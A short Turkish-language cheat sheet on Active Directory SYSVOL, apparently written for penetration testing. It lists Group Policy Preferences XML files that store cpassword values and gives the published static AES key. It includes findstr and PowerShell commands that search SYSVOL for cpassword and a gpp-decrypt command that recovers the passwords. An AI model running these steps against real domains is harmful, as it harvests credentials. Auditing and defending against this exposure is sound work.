# SYSVOL Dizini

```text
C:\Windows\SYSVOL
\\Domain_Name\SYSVOL
```

## GPP (Group Policy Preferences)

```text
1. Groups.xml (Yerel Kullanıcılar ve Gruplar)
...\<GPO_GUID>\Machine\Preferences\Groups\Groups.xml
cpassword --> AES256 (Statik Anahtar)

Static Key: 4e 99 06 e8 fc b6 6c c9 fa f4 93 10 62 0f fe e8 f4 96 e8 06 cc 05 79 90 20 9b 09 a4 33 b6 6c 1b

2. ScheduledTasks.xml (Zamanlanmış Görevler)
...\Machine\Preferences\ScheduledTasks\ScheduledTasks.xml

3. Services.xml (Sistem Servisleri)
...\Machine\Preferences\Services\Services.xml

4. DataSources.xml (ODBC Bağlantıları)
...\Machine\Preferences\DataSources\DataSources.xml
```

### SYSVOL İçinde `cpassword` Arama ve Şifre Çözme

```cmd
findstr /s /i "cpassword" \\<DomainController>\SYSVOL\*.xml
```

```powershell
Get-ChildItem -Path "\\$env:USERDNSDOMAIN\SYSVOL" -Recurse -Filter *.xml | Select-String "cpassword"
```

```bash
gpp-decrypt "AES256_CYPHERTEXT"
```

## GPO (Group Policy Object)

```ldap
(objectClass=grouppolicyContainer)
```

| Öznitelik | Açıklama |
|-----------|----------|
| `displayName` | GPO'nun insan tarafından okunabilir adı (örn: `"Default Domain Policy"`). |
| `gPCFileSysPath` | GPO'nun dosya sistemindeki (SYSVOL) yolu. |
| `whenCreated` | İlkenin oluşturulma tarihi. |
| `versionNumber` | GPO'nun güncel sürümü. |
